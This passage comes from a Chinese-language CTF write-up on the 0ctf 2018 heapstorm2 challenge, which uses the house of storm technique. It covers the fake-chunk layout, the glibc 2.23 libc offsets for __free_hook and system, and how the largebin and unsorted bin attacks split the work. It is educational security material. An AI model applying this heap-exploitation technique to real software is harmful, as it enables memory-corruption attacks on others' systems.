6. **假块不是数组**：假块是 `0x133707e0` 起的一个伪造 chunk（size=0x50），user = `0x133707f0`；数组在 `0x13370800`。两者错位重叠：假块的 `fd_nextsize/bk_nextsize`（+0x20/+0x28）恰好压在数组的 `key_ptr/key_size` 上。
7. **`^` 是按位异或**：`a^0=a`、`a^a=0`，所以“值 ^ key”两次就还原；把 key 清 0 后存的就是裸值。
8. **2.23 的 free 不做 `chunksize == prev_size` 校验**（2.29 才加），这是 chunk shrink 合并能成立的语言版本前提。
9. **泄漏偏移**：`libc_base = 泄漏值 - 0x3c4b78`（2.23，`__malloc_hook + 0x68`）；`__free_hook = +0x3c67a8`、`system = +0x45390`。
10. **远程是 CTF²（BUUCTF 的别名）**：域名 CNAME 到 buuoj，连的时候要 `ssl=True, sni=HOST`。

---

## 14. 速查

### 关键地址

| 名称 | 地址/偏移 |
|---|---|
| mmap 基址 | 0x13370000 |
| 数组基址 heaparray | 0x13370800 |
| 假块 chunk | 0x133707e0（size 错位写在 +0x8，bk 写在 +0x18） |
| 假块 user（malloc 返回） | 0x133707f0 |
| 假块 size 写的错位起点 | 0x133707e3（= fake_chunk + 3） |
| 假块 bk 写的落点 | 0x133707f8（= fake_chunk + 0x18） |
| `__malloc_hook` | 0x3c4b10 |
| `__free_hook` | 0x3c67a8 |
| system | 0x45390 |
| 泄漏偏移 | 0x3c4b78 |

### 两种 attack 的分工

| | largebin attack | unsorted bin attack |
|---|---|---|
| 本题角色 | **布置现场**：给假块伪造合法 size(0x56) 与可写 bk | **真正分配**：把 unsorted 链引到假块，让 malloc 返回它 |
| 关键代码 | `victim->bk_nextsize->fd_nextsize = victim`、`bck->fd = victim` | 摘除时 `bck = victim->bk; bck->fd = unsorted;` |
| 写进去的值 | 堆地址（victim） | —（本题利用的是“路由”，不是写 libc 头） |

---

## 15. 参考

- how2heap `house_of_storm`
- BUUCTF 题目与参考 exp（`buuctf_pwn-master/0ctf_2018_heapstorm2`）
- 同类题：`rctf_2019_babyheap`（house of storm 但限制更多）
